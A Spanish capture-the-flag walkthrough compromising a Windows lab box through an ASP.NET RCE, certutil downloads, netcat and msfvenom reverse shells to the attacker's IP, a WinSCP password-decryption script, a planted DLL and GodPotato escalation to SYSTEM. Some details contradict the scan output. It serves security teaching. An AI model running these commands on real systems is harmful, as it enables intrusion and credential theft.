# Máquina DarkTrust

#### OS: Windows
#### Tier: Medium
#### Released on: 10/12/2026
#### IP de ejemplo: 10.129.211.100

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open -Pn -n --min-rate 5000 -vvv 10.129.211.100
```
el argumento -sS indica a nmap que queremos realizar un TCP SYN "Stealth" Scan, que a diferencia de un TCP Connect Scan (-sT) no concluye el Three Way Handshake (SYN - ACK - SYN-ACK) sino que manda un RST packet al final, no cerrando la conexión, lo que en ciertos casos evita la detección y registro en logs. Además es mucho más rápido que el TCP Connect Scan.

Los resultados arrojan lo siguiente:

```
PORT     STATE SERVICE       REASON
443/tcp  open  https         syn-ack ttl 127
3389/tcp open  ms-wbt-server syn-ack ttl 127
```

dos puertos abiertos: 22/SSH y 80/HTTP. 
Vamos a lanzar los scripts básicos de nmap con el argumento -sC y tratemos de detectar la versión para cada servicio con -sV. Además lo exportaremos en el formato nativo de nmap al archivo `scriptsVersion`
```
nmap -sCV -p443 --min-rate 5000 10.129.211.100 -oN scriptsVersion
```
```
PORT    STATE SERVICE  VERSION
443/tcp open  ssl/http Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| tls-alpn: 
|_  http/1.1
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Not valid before: 2026-12-10T05:40:49
|_Not valid after:  2126-12-10T05:50:44
|_http-title: DarkTrust Advisory
| http-methods: 
|_  Potentially risky methods: TRACE
|_ssl-date: TLS randomness does not represent time
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```
No tenemos credenciales válidas, por lo que entaremos a enumerar el servidor web del puerto 443.

![imagen](assets/dark-front.png)


parece una página estática (las rutas llevan a https://10.129.211.100/#ruta). Revisamos el código fuente con Ctrl + u, pero este no revela nada descriptivo.

Probemos con whatweb, una herramienta que detecta tecnologías desde consola
```
❯ whatweb https://10.129.211.100/
https://10.129.211.100/ [200 OK] ASP_NET[4.0.30319], Country[RESERVED][ZZ], Email[inquiries@darktrust.com], HTML5, HTTPServer[Microsoft-IIS/10.0], IP[10.129.211.100], Microsoft-IIS[10.0], Title[DarkTrust Advisory], X-Powered-By[ASP.NET]
```

muestra una versión de ASP_NET, si buscamos en internet por CVEs asociados vemos lo siguiente:

![imagen](assets/dark-asp.png)

unauthenticated RCE, perfecto. Usemos [este](https://github.com/Rex50527/CVE-2026-142748) PoC de Rex50527, guardaremos el .py como nemesiis.py, haciendo referencia al codename de la vulnerabilidad, y tratamos de ejecutar comandos

![imagen](assets/dark-rce.png)

## Initial Infiltration

tenemos RCE confirmado, establezcamos una reverse shell a nuestro equipo en la red tun0, se puede revisar con `ip a show tun0`. 

Los pasos que usaremos para recibir una reverse shell explotando esta vulnerabilidad de RCE son:

1. servimos el binario de netcat (nc.exe) en un servidor http en el puerto 8000
```
❯ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```
2. ejecutamos un comando desde nemesiis.py que descargue ese archivo con `certutil`. En este caso mi ip tun0 es 10.10.14.195
```
❯ python3 nemesiis.py --target https://10.129.211.100/ --insecure --cmd "certutil -urlcache -split -f http://10.10.14.195:8000/nc.exe C:\Users\Public\nc.exe"
```
3. nos ponemos en escucha en un puerto distinto, por ejemplo el 8443
```
❯ rlwrap nc -lvnp 8443
```
4. llamamos al nc.exe y le indicamos mandar una cmd a nuestro equipo por el puerto 8443
```
❯ python3 nemesiis.py --target https://10.129.211.100/ --insecure --cmd "C:\Users\Public\nc.exe -e cmd 10.10.14.195 8443"
```
deberíamos ver la conexión llegar a nuestro listener
```
❯ rlwrap nc -lvnp 8443
Listening on 0.0.0.0 8443
Connection received on 10.129.211.100 56754
Microsoft Windows [Version 10.0.26100.33296]
(c) Microsoft Corporation. All rights reserved.

c:\Windows\System32\inetsrv>whoami
whoami
darktrust\svc_web
```

podemos encontrar la user.txt en C:\Users\svc_web\Desktop\user.txt

## Lateral Movement 

investigamos el equipo, vemos que no tenemos ningún privilegio interesante

![imagen](assets/dark-priv1.png)

en la carpeta C:\Users vemos el usuario sarah, nuestro objetivo antes de Administrator

![imagen](assets/dark-users.png)


otro check rutinario es revisar `C:\Program Files`, para ver si existe algún programa que pueda aportar información

![imagen](assets/dark-files.png)

vemos WinSCP, relacionado al RDP, lo que no es muy común. Al entrar vemos diversos archivos

![imagen](assets/dark-scp.png)

podemos buscar por archivos críticos relacionados a WinSCP

![imagen](assets/dark-ini.png)

interesante, veamos pues el archivo WinSCP.ini

![imagen](assets/dark-pass.png)


vemos el usuario sarah y la contraseña en tipo HEX encodeada, un simple script puede ayudarnos a decodear el blob:

```python
SIMPLE_STRING = "0123456789ABCDEF"
SIMPLE_MAGIC  = 0xA3
PW_FLAG       = 0xFF

def dec_next_char(data, pos):
    a = SIMPLE_STRING.index(chr(data[pos]))
    b = SIMPLE_STRING.index(chr(data[pos + 1]))
    return ~(((a << 4) + b) ^ SIMPLE_MAGIC) & 0xFF, pos + 2

def decrypt(hostname, username, password_hex):
    data = password_hex.encode("ascii")
    pos  = 0
    flag, pos = dec_next_char(data, pos)
    if flag == PW_FLAG:
        pos += 2
        length, pos = dec_next_char(data, pos)
    else:
        length = flag
    offset, pos = dec_next_char(data, pos)
    pos += offset * 2
    result = ""
    for _ in range(length):
        ch, pos = dec_next_char(data, pos)
        result += chr(ch)
    key = username + hostname
    if flag == PW_FLAG and result.startswith(key):
        return result[len(key):]
    return result

# --- call it ---
print(decrypt("darktrust.htb", "sarah", "<ENCRYPTED_BLOB>"))   
```
el output muestra el dominio, usuario y contraseña. 
```
❯ python3 decrypt.py
sarahdc.darktrust.htbeHZGymcLkQnN7! (sarah dc.darktrust.htb eHZGymcLkQnN7!)
```
Netexec lo marca como (Pwn3d!)

![imagen](assets/dark-rdp.png)

podemos conectarnos via xfreerdp3`:
```
❯ xfreerdp3 /u:sarah /p:eHZGymcLkQnN7! /v:10.129.211.100 /cert:ignore /dynamic-resolution
```
esperamos dos prompts, el primero de permisos de Microsoft, podemos dar enter o elegir un número. En ese momento se carga sconfig, y ahí pulsaremos 15 para establecer una `powershell`

![imagen](assets/dark-sconf.png)

estamos en el sistema como el usuario sarah. 

## Privilege Escalation

sarah, al igual que svc_web, no cuenta con privilegios explotables. Enumeremos la información general del sistema con systeminfo

![imagen](assets/dark-sys.png)

la build de Windows es la 26100. Una búsqueda rápida menciona la vulnerabilidad `CVE-2026-88235`, el recientemente parcheado (10/11/26) exploit conocido como `TrustFall`.

podemos clonar [este](https://github.com/crisprss/CVE-2026-88235) repositorio en nuestro equipo para explotar la vulnerabilidad.
```
❯ git clone https://github.com/crisprss/CVE-2026-88235
```
nos dirigimos a la carpeta src/ y ejecutamos el siguiente comando, que compilará el binario `poc.c` para crear el `poc.exe` malicioso
```
❯ x86_64-w64-mingw32-gcc -o poc.exe poc.c -lole32 -luuid -municode
```
debería aparecer `poc.exe` en la carpeta actual de trabajo.

por último debemos crear el .dll malicioso, para que se nos mande una reverse shell. Es importante mantener el nombre tzres.dll
```
❯ msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_TUN0 LPORT=9001 -f dll -o
tzres.dll
```
la carpeta debería verse así: 
```
.
├── poc.c
├── poc.exe
├── poc.h
└── tzres.dll
```
los servimos con un servidor http con Python3 y metamos el .exe y el .dll a C:\Users\Public via certutil
```
certutil -urlcache -split -f http://10.10.14.195:8000/poc.exe C:\Users\Public\poc.exe

certutil -urlcache -split -f http://10.10.14.195:8000/tzres.dll C:\Users\Public\tzres.dll
```

![imagen](assets/dark-cert.png)

ahora copiamos el dll malicioso al directorio C:\Windows\System32\wbem, donde lo espera el sistema

```
C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
```

```
operation:   copy
type:       File
src:         C:\Users\Public\tzres.dll
dst:         C:\Windows\System32\wbem    
name:        tzres.dll                                 
[*] COPY DATA SUCCESS    
target-exists: yes                                        
```

levantamos el listener que usamos en msfvenom para crear el payload, e iniciamos el dll usando un comando como systeminfo

![imagen](assets/dark-net.png)

estamos como un nuevo usuario: `nt authority\network service`

enumerando privilegios tenemos el permiso `SeImpersonatePrivilege`. Podemos explotarlo para impersonar al administrador usando GodPotato.exe, que podéis encontrar aquí https://github.com/BeichenDream/GodPotato 

lo descargamos con certutil como antes, y lo guardamos como `C:\Users\Public\gp.exe`
```
certutil -urlcache -split -f http://10.10.14.195:8000/GodPotato.exe C:\Users\Public\gp.exe
```

![imagen](assets/dark-pot.png)

por último, podemos mandarnos una reverse shell por nc.exe, que descargamos igual que antes
```
certutil -urlcache -split -f http://10.10.14.195:8000/nc.exe C:\Users\Public\nc.exe
```

```
C:\Users\Public\gp.exe -cmd "cmd /c C:\Users\Public\nc.exe ATTACKER_tun0 9002 -e cmd.exe"
```
escuchamos en el puerto 9002

```
❯ rlwrap nc -lvnp 9002
Listening on 0.0.0.0 9002
Connection received on 10.129.211.204 61233
Microsoft Windows [Version 10.0.26100.33296]
(c) Microsoft Corporation. All rights reserved.

C:\Users\Public>whoami
whoami
nt authority\system
```
tenemos una shell como el usuario `SYSTEM` tras haber explotado la vulnerabilidad TrustFall para hacer movimiento lateral y llegar a un usuario con SeImpersonatePrivilege activado. 

La root.txt está en `C:\Users\Administrator\Desktop\root.txt`


### Resumen: ASP_NET + IIS NemesIIS RCE, WinSCP credential leakeage, WinSCP password decryption, CVE-2026-88235 (TrustFall) exploit, GodPotato.exe for SeImpersonatePrivilege privilege escalation.
